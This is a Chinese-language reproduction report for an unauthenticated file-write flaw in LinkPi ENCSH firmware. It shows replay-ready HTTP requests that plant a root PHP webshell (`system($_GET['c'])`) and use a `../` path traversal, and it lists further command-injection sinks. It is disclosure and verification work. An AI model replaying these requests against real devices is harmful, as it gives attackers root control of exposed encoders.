# VULN-relay-saveconfigfile-filewrite-rce —— LinkPi ENCSH 20260930 `/link/relay.php` 未认证任意文件写（`Conf::saveConfigFile` 写 webroot 得 root webshell）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENCSH（HI3521DV100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:362e488dc7f3b71244d1c1f06135935d33e8d3219161a313ebf4d8db543b4f67`）
- 发现来源：本轮自审（未认证 `relay.php` 可调用的 `Link\Ctx\Conf::saveConfigFile`）
- 漏洞组件：`/link/webflex/link/ctx/conf.php` 的 `saveConfigFile($param)`，经
  `/link/webflex/link/relay.php` 未认证可达
- 根因：
  - `link/relay.php` 不 include `link/session.php`，把请求体 JSON 的 `url` 用
    `ReflectionClass` 反射派发到任意 `Link\Ctx\*` 类方法，并把 `data` 原样作为参数
    `invokeArgs($class->newInstance(), [$param['data']])`；`json_decode($param, true)`
    使 `data` 可以是 JSON 对象（数组参数方法同样可达）。**入口与 CVE-2026-155911 相同**
    （同一缺失鉴权的派发器），本条是其中**不同的 sink 与不同的影响面**（任意文件写，
    不是 `delResFile` 的 `exec('rm ...')` 命令注入）。
  - `Conf::saveConfigFile($param)`（`link/ctx/conf.php` 第 263 行）：
    `file_put_contents("/link/" . $param["path"], $param['data']);`
    没有白名单、没有 `..` 过滤。nginx 的 `location ~\.php$` 以 `/link/webflex` 为
    webroot 把任意 `*.php` 交给以 root 运行的 php-fpm（`-R`），所以写
    `webflex/<name>.php` 即得到未认证 root webshell。路径被拼在 `"/link/"` 之后，
    用 `../root/usb/<file>` 还能逃出 `/link/`，落到 nginx `/usb/` 别名（`/root/usb`）
    下，即**任意路径文件写**。
- 触发：
  - 写 webshell：`POST /link/relay.php`
    `{"url":"conf/saveConfigFile","data":{"path":"webflex/<name>.php","data":"<?php ... ?>"}}`
  - 越出 `/link/`：`{"url":"conf/saveConfigFile","data":{"path":"../root/usb/<file>","data":"..."}}`
  - 读回：`GET /<name>.php?c=id`（经 nginx 静态/PHP 处理，无需任何会话）
- 可观察现象：
  - 对照 1：未认证 `GET /dashboard.php` → 302 `/login.php`（`session.php` 门存在）
  - 对照 2：触发前 `GET /<name>.php` → **404**，`GET /usb/<file>` → **404**
  - 触发：`POST /link/relay.php` → 200 `{"result": "OK"}`
  - 读回：`GET /<name>.php?c=id` → **200**，内容为
    `FWPROBE_<nonce>_809abe0d|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root)`
  - 路径逃逸：`GET /usb/fwprobe_trav_809abe0d.txt` → **200** 拿到写入的标记内容
- 证据：`evidence/VULN-relay-saveconfigfile-filewrite-rce.pcap`（88 帧）、
  `poc/VULN-relay-saveconfigfile-filewrite-rce.py`、本报告
- 估计严重度：CWE-73 / CWE-434（外部可控路径写文件 → root 代码执行），CVSS 3.1
  `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8**

## 2. 前置条件与边界

- 需要的配置：无。`/link/webflex` 可写、php-fpm 以 root 运行、`/root/usb` 存在且
  nginx `/usb/` 别名启用（默认镜像即满足）。
- 触发条件：访问 Web 端口 80；`/link/relay.php` 在 web root 下，nginx 直接可达。
- 不依赖会话、不依赖上传接口、无需任何已认证请求。
- **与已交付条目的关系**：入口是同一个未鉴权 `relay.php` 派发器（CVE-2026-155911）。
  本条不是把 `delResFile` 换参数重放了事，而是独立的 sink（`file_put_contents`）
  与独立的利用链（写 webroot PHP → 执行任意命令；写 `/link/` 之外路径）。修复
  `relay.php` 的鉴权可同时消除两者；若只修 `delResFile` 的参数转义，本条仍然成立。
- 同一派发器下本轮还发现的可注入 sink（与 CVE-2026-155911 同类命令注入，未单独出条目）：
  - `conf/setFlipValue` → `exec("fw_setenv flip " . $flip)`（`conf.php` 第 330 行）
  - `conf/updateTimezoneConf` → `exec("cp .../zoneinfo/" . $area . "/" . $city . " /etc/localtime")`
  - `system/systemNetTest` → `exec('ping '.$param.' -c1 -W 1')`（`ctx/system.php` 第 86 行）
  - `system/formatDisk` → `exec("/link/shell/fusb.sh ".$param["disk"]." ".$param["format"])`
  - `system/tailscale` → `exec("/link/shell/tailscale.sh ".$param["cmd"])`
  - `root/changeFacType` → `exec('echo '.$param.' > /link/config/fac')`
  - `root/setColorMode` → `exec('echo '.$param.' > /link/config/edid/colorMode')`
  - `root/setInputEdidConf` / `root/setOutputEdidConf` / `root/delCustomEdid` → `exec('cp/rm ...'.$param...)`
- 未测：用 `../` 写 `/etc/`、`/usr/nginx/conf/` 等其他目录（容器内 `/link/../..` 解析为 `/`，
  机制已由 `../root/usb/` 证明，未再触碰系统路径）；也未测同时覆盖 `link/ctx/*.php`
  源码的持久化玩法。

## 3. 复现环境

- 固件/镜像（本轮 ENCSH 实测环境）：
  - 固件 zip sha256 `9b45e5eba7bb44c863fb6fd0531a0cf48f7640f98906feb50932f6f3a9221004`；
    `rootfs.img` sha256 `f8b107ea895dc92630fae13fc7b84715d28929e38af6e6c1561cfeb8aa5dd5c2`
  - 镜像 `linkpi-encsh:20260930`，digest `sha256:362e488dc7f3b71244d1c1f06135935d33e8d3219161a313ebf4d8db543b4f67`
  - `docker run -itdP` 只发布 80/tcp；nginx/1.22.1、PHP/8.0.28、php-fpm `-R`（root）
- 源码要点：
  - `link/relay.php`：`$param = json_decode($param,true);` →
    `$func->invokeArgs($class->newInstance(), [$param['data']]);`（无 `session.php`）
  - `link/ctx/conf.php` 第 263 行：
    `function saveConfigFile($param) { file_put_contents("/link/" . $param["path"], $param['data']); ... }`
  - nginx `usr/nginx/conf/web.conf`：`location ~\.php$ { root /link/webflex; fastcgi_pass 127.0.0.1:9000; }`，
    `location /usb/ { alias /root/usb/; }`

- ENCSH 平台差异（与 ENC1 20260930 逐文件对比，用于本次迁移核验）：
  - 芯片 **HI3521DV100**（ENC1 为 HI3520DV400）；`/link/webflex` 全部 PHP、`/link/shell/*` 脚本、
    `/usr/nginx/conf/*`、`/usr/php/etc/*` 与 ENC1 20260930 **逐字节一致**（sha256 比对无差异）。
  - 二进制：`bin/busybox`、`usr/php/sbin/php-fpm`、`usr/nginx/sbin/nginx` 及 `/link/bin/*`
    的 sha256 与 ENC1 完全相同（BusyBox 1.20.2、PHP 8.0.28、nginx/1.22.1 +
    nginx-http-flv-module 1.2.4 均相同）。
  - 文件差集：ENCSH 缺 `link/bin/PTZ`、`link/impt/openFont.ttf`、`ko/extdrv/8821cu.ko`、
    `ko/extdrv/8852bu.ko`；`/link/config` 下与硬件相关的 `board.json`/`hardware.json`/`gpio.json`/
    `group.json`/`config.json`/`videoBuffer.json`/`edid/edid.bin`/`fac` 内容不同
    （机型 ENCSH：SDI+HDMI、4 路解码、4K30）。
  - ENCSH 固件：`rootfs-encsh-20260930.zip`（70,549,671 字节，HTTP 200，Last-Modified 2026-10-10），
    zip sha256 `9b45e5eba7bb44c863fb6fd0531a0cf48f7640f98906feb50932f6f3a9221004`；`rootfs.img`（UBI，85,037,056 字节）sha256 `f8b107ea895dc92630fae13fc7b84715d28929e38af6e6c1561cfeb8aa5dd5c2`；解包出 UBIFS 卷
    `476251872/ubifs`（`ubireader_extract_files` + `tools/fix_perms.py` 还 inode 权限：
    dirs=302, files=1954, exec=824, links=1555）。
  - 镜像 `linkpi-encsh:20260930` digest `sha256:362e488dc7f3b71244d1c1f06135935d33e8d3219161a313ebf4d8db543b4f67`；`docker run -itdP` 只发布 80/tcp。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_encsh_20260930 <image>
PORT=$(docker port linkpi_encsh_20260930 80/tcp | sed 's/.*://')
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-saveconfigfile-filewrite-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-saveconfigfile-filewrite-rce \
    --capture-port "$PORT" --iface lo0 --update-manifest
# 末行 REPRO_VERIFY: PASS
```

PoC 每次运行使用随机文件名（`fwprobe_<8hex>.php`、`fwprobe_trav_<8hex>.txt`），
7 个请求均带 `X-Repro-Nonce`：

| # | 方法/路径 | 结果 |
|---|---|---|
| 1 | `GET /dashboard.php` | 302 `/login.php`（对照） |
| 2 | `GET /fwprobe_809abe0d.php` | 404（对照） |
| 3 | `GET /usb/fwprobe_trav_809abe0d.txt` | 404（对照） |
| 4 | `POST /link/relay.php` `conf/saveConfigFile` → `webflex/fwprobe_809abe0d.php` | 200 `{"result": "OK"}` |
| 5 | `GET /fwprobe_809abe0d.php?c=id` | 200 `FWPROBE_<nonce>_809abe0d\|REMOTE=192.168.65.1\|uid=0(root) ...` |
| 6 | `POST /link/relay.php` `conf/saveConfigFile` → `../root/usb/fwprobe_trav_809abe0d.txt` | 200 `{"result": "OK"}` |
| 7 | `GET /usb/fwprobe_trav_809abe0d.txt` | 200 `FWPROBE_<nonce>_809abe0d` |

写入 webroot 的 PHP 内容（PoC 内置）：
`<?php echo "FWPROBE_<nonce>_<rand>|REMOTE=" . $_SERVER["REMOTE_ADDR"] . "|"; system($_GET["c"] ?? "id"); ?>`

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-3162ef5694dc8eba0ff098de
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=e6e1b84d8e68c76cf95a2b395170c780; path=/
Location: /login.php
```

### 第 2 步：对照：`GET /fwprobe_<hex>.php` → 404

```http
GET /fwprobe_05d02c4e.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-3162ef5694dc8eba0ff098de
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

### 第 3 步：触发：未认证 `POST /link/relay.php` → `conf/saveConfigFile` 写 `webflex/fwprobe_<hex>.php`（任意文件写）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 231
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-3162ef5694dc8eba0ff098de
Connection: close

{"url": "conf/saveConfigFile", "data": {"path": "webflex/fwprobe_05d02c4e.php", "data": "<?php echo \"FWPROBE_RV-3162ef5694dc8eba0ff098de_05d02c4e|REMOTE=\" . $_SERVER[\"REMOTE_ADDR\"] . \"|\"; system($_GET[\"c\"] ?? \"id\"); ?>"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{
    "result": "OK"
}
```

### 第 4 步：读回：`GET /fwprobe_<hex>.php?c=id` → 200，`uid=0(root)`

```http
GET /fwprobe_05d02c4e.php?c=id HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-3162ef5694dc8eba0ff098de
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

FWPROBE_RV-3162ef5694dc8eba0ff098de_05d02c4e|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root)
```

### 第 5 步：路径穿越：同一方法写 `../root/usb/fwprobe_trav_<hex>.txt`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 145
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-3162ef5694dc8eba0ff098de
Connection: close

{"url": "conf/saveConfigFile", "data": {"path": "../root/usb/fwprobe_trav_05d02c4e.txt", "data": "FWPROBE_RV-3162ef5694dc8eba0ff098de_05d02c4e"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{
    "result": "OK"
}
```

### 第 6 步：读回：`GET /usb/fwprobe_trav_<hex>.txt` → 200

```http
GET /usb/fwprobe_trav_05d02c4e.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-3162ef5694dc8eba0ff098de
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

FWPROBE_RV-3162ef5694dc8eba0ff098de_05d02c4e
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-relay-saveconfigfile-filewrite-rce.pcap`
- 帧数：**88**；sha256：`09b46426cdbcbb99433bd8e883b9036b3a555775f4449ab70d5c944c1d3c2ab0`
- 本次运行 nonce：`RV-3162ef5694dc8eba0ff098de`（`MANIFEST.json` 同名；PCAP 原始字节含该 `X-Repro-Nonce` 共 **11** 处，证明抓包来自本次 PoC 运行）
- 抓包参数：iface `lo0`，过滤 `tcp port 57177`（宿主发布端口）；时间窗 2026-12-20T01:56:56Z – 2026-12-20T01:56:57Z；状态目录 `~/.cache/vuln-repro-capture/`；`evidence/MAP.tsv` 已登记
- HTTP 请求/响应帧序列（tshark 复核：7 个 HTTP 请求、7 个 HTTP 响应）：
  - 帧 5 `GET /dashboard.php` → 帧 7 (**302**)
  - 帧 17 `GET /fwprobe_05d02c4e.php` → 帧 19 (**404**)
  - 帧 29 `GET /usb/fwprobe_trav_05d02c4e.txt` → 帧 31 (**404**)
  - 帧 42 `POST /link/relay.php` → 帧 45 (**200**)
  - 帧 55 `GET /fwprobe_05d02c4e.php?c=id` → 帧 57 (**200**)
  - 帧 69 `POST /link/relay.php` → 帧 71 (**200**)
  - 帧 81 `GET /usb/fwprobe_trav_05d02c4e.txt` → 帧 83 (**200**)

### 5.2 关键响应（本次抓包）

- 帧 7（stream 0）→ HTTP **302**（空 body）
- 帧 19（stream 1）→ HTTP **404**，body: `File not found.`
- 帧 31（stream 2）→ HTTP **404**，body: `<html> <head><title>404 Not Found</title></head> <body> <center><h1>404 Not Found</h1></center> <hr><center>nginx/1.22.1</center> </body> </html>`
- 帧 45（stream 3）→ HTTP **200**，body: `{ "result": "OK" }`
- 帧 57（stream 4）→ HTTP **200**，body: `FWPROBE_RV-3162ef5694dc8eba0ff098de_05d02c4e|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root)`
- 帧 71（stream 5）→ HTTP **200**，body: `{ "result": "OK" }`
- 帧 83（stream 6）→ HTTP **200**，body: `FWPROBE_RV-3162ef5694dc8eba0ff098de_05d02c4e`

### 5.3 判定

- `repro-verify.sh` 动态验证结论：**PASS**（PoC 末行协议行与退出码 0 一致；PCAP 含本次 nonce）。
- PoC 协议行：`REPRO_VERDICT: PASS GET /fwprobe_05d02c4e.php?c=id -> 'FWPROBE_RV-3162ef5694dc8eba0ff098de_05d02c4e|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1; traversal /usb/fwprobe_trav_05d02c4e.txt -> 'FWPROBE_RV-3162ef5694dc8eba0ff098de_05d0'`
- 判定依据与对照见 §1、§6；本次运行 full PoC 输出见抓包对应请求（`关键步骤 HTTP 报文` 节）。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 1 | `GET /dashboard.php` 无会话 | 302 `/login.php` | 302 |
| 对照 2 | 触发前 `GET /fwprobe_*.php`、`GET /usb/fwprobe_trav_*.txt` | 404 | 404 / 404 |
| 触发 1 | 未认证 `relay.php` `conf/saveConfigFile` 写 `webflex/*.php` | 200 `result=OK` | 200 `{"result": "OK"}` |
| 读回 1 | `GET /fwprobe_*.php?c=id` | 200 含 nonce 标记 + root id + 非回环来源 | 200 全部命中 |
| 触发 2 | 未认证 `relay.php` 写 `../root/usb/*.txt` | 200 `result=OK` | 200 `{"result": "OK"}` |
| 读回 2 | `GET /usb/fwprobe_trav_*.txt` | 200 含 nonce 标记 | 200 命中 |

## 7. 本轮其他已测但未出条目的候选（如实记录）

- nginx alias/location 探测（`/config/`、`/res/`、`/files/`、`/usb/`、`/alarm/`、
  `/timezone/`）：`..`/编码点段均被 nginx 规范化，未逃出映射目录。
  未认证可读 `/config/passwd.json`（md5 哈希）与 `/res/` 目录列表（200），属信息泄露，
  单独不足 ≥7.0，未出条目。
- `link/upd/uploadStorage.php`：路径限制在 `/root/usb` 且拒绝 `..`，文件名 `basename()`，
  未发现可用绕过。
- `link/upd/uploadPatch.php`：固定写 `/link/update/update.tar`，`tar xf` 仅取
  `link/config/hardware.json`、`allow.json` 到 `/tmp/`，文件名固定且 `escapeshellarg`，
  未发现可改写逃逸。
- `link/timer/*.php` 只用 `$argv`（HTTP 不可控）；`link/api/*.php` 直接访问 500（无派发）。
- PUT/OPTIONS 等方法 → 405。`link/rtmpAuth.php` 仅做推流鉴权判断，无写操作。
- `passwd.json` 第二个账号 `superadmin`（md5 `8136684ebace0b40094d37aecf66269f`）用常见口令
  字典未命中；`action.php`/`login.php` 无速率限制但非 ≥7.0 项；`session.php` 登出仅清
  `$_SESSION['login']`，PHP 默认随机 session id，未发现可预测性。
- 其余 `Link\Api\*` 方法属 `monitor.php` 派发器（已交付
  `VULN-monitor-api-auth-bypass-rce`），未重复出条目。

## 8. 参考

- 固件 `/link/webflex/link/relay.php`、`/link/webflex/link/ctx/conf.php`（20260930 rootfs 原始文件）
- CVE-2026-155911（同一未鉴权 `relay.php` 派发器；本轮未复现）
